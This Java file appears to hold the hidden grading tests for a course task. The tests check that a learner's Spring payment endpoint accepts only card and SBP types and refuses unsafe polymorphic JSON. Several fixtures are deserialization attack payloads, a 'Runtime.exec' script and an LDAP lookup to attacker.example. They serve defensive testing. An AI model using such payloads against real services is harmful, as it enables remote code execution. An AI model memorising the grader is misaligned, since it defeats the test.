import com.fasterxml.jackson.databind.ObjectMapper;
import org.springframework.http.MediaType;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.mock.web.MockHttpServletResponse;
import org.springframework.test.web.servlet.MockMvc;
import taskkit.TaskApp;
import visual.TestKit;

import java.util.List;
import java.util.Map;

import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;

/** Hidden tests: the real Spring MVC stack, Jackson and Spring Data JPA through MockMvc, over an H2 payments table. */
public class Main {

    private static final ObjectMapper JSON = new ObjectMapper();
    private static JdbcTemplate jdbc;
    private static MockMvc mvc;

    public static void main(String[] args) {
        // Built once, before the cases: the learner's entities, repository and
        // controllers wired as Spring Boot would wire them.
        TaskApp app = TaskApp.start("payment-type",
                "create table payments (order_id varchar(40) primary key, payload varchar(2000))",
                StoredPayment.class, PaymentRepository.class, PaymentController.class);
        jdbc = app.jdbc();
        mvc = app.mvc();

        TestKit.run(5000,
                TestKit.test("a card payment sent with type \"card\" is accepted and read back",
                        List.of(200, "card", "4242"), () -> {
                            reset();
                            int status = pay("{\"orderId\":\"o-1\",\"method\":{\"type\":\"card\",\"last4\":\"4242\"}}");
                            return withView(status, "o-1");
                        }),
                TestKit.test("an SBP payment sent with type \"sbp\" is accepted and read back",
                        List.of(200, "sbp", "+79990001122"), () -> {
                            reset();
                            int status = pay("{\"orderId\":\"o-2\",\"method\":{\"type\":\"sbp\",\"phone\":\"+79990001122\"}}");
                            return withView(status, "o-2");
                        }),
                TestKit.test("an unknown payment type is refused with 400 and nothing is stored", List.of(400, 0), () -> {
                    reset();
                    int status = pay("{\"orderId\":\"o-3\",\"method\":{\"type\":\"crypto\",\"wallet\":\"x\"}}");
                    return List.of(status, rows());
                }),
                TestKit.test("a request whose type names ScriptedPayment is refused with 400 and runs nothing",
                        List.of(400, 0, List.of()), () -> {
                            reset();
                            int status = pay("{\"orderId\":\"o-4\",\"method\":{\"type\":\"ScriptedPayment\","
                                    + "\"script\":\"Runtime.exec('calc')\"}}");
                            return List.of(status, rows(), Sink.calls());
                        }),
                TestKit.test("a stored payload written by another service and naming ReportExporter runs nothing",
                        List.of("not shown", List.of()), () -> {
                            reset();
                            jdbc.update("insert into payments values ('o-5', ?)",
                                    "[\"ReportExporter\",{\"target\":\"ldap://attacker.example/x\"}]");
                            return List.of(shown("o-5"), Sink.calls());
                        }),
                TestKit.test("a stored payload naming ScriptedPayment runs nothing",
                        List.of("not shown", List.of()), () -> {
                            reset();
                            jdbc.update("insert into payments values ('o-6', ?)",
                                    "[\"ScriptedPayment\",{\"script\":\"Runtime.exec('calc')\"}]");
                            return List.of(shown("o-6"), Sink.calls());
                        })
        );
    }

    private static void reset() {
        jdbc.update("delete from payments");
        Sink.reset();
    }

    private static int rows() {
        return jdbc.queryForObject("select count(*) from payments", Integer.class);
    }

    private static int pay(String body) throws Exception {
        return mvc.perform(post("/payments").contentType(MediaType.APPLICATION_JSON).content(body))
                .andReturn().getResponse().getStatus();
    }

    /** The POST status, then the kind and detail GET /payments/{id} shows. */
    private static List<Object> withView(int status, String orderId) throws Exception {
        MockHttpServletResponse r;
        try {
            r = mvc.perform(get("/payments/" + orderId)).andReturn().getResponse();
        } catch (Exception e) {
            return List.of(status, "GET failed: " + rootMessage(e));
        }
        if (r.getStatus() != 200) {
            return List.of(status, "GET answered " + r.getStatus());
        }
        Map<?, ?> view = JSON.readValue(r.getContentAsString(), Map.class);
        return List.of(status, String.valueOf(view.get("kind")), String.valueOf(view.get("detail")));
    }

    private static String rootMessage(Throwable e) {
        while (e.getCause() != null) {
            e = e.getCause();
        }
        return e.getClass().getSimpleName() + ": " + e.getMessage();
    }

    /** "shown" when GET answers 200, "not shown" for an error status or an exception. */
    private static String shown(String orderId) {
        try {
            int status = mvc.perform(get("/payments/" + orderId)).andReturn().getResponse().getStatus();
            return status == 200 ? "shown" : "not shown";
        } catch (Exception e) {
            return "not shown";
        }
    }
}
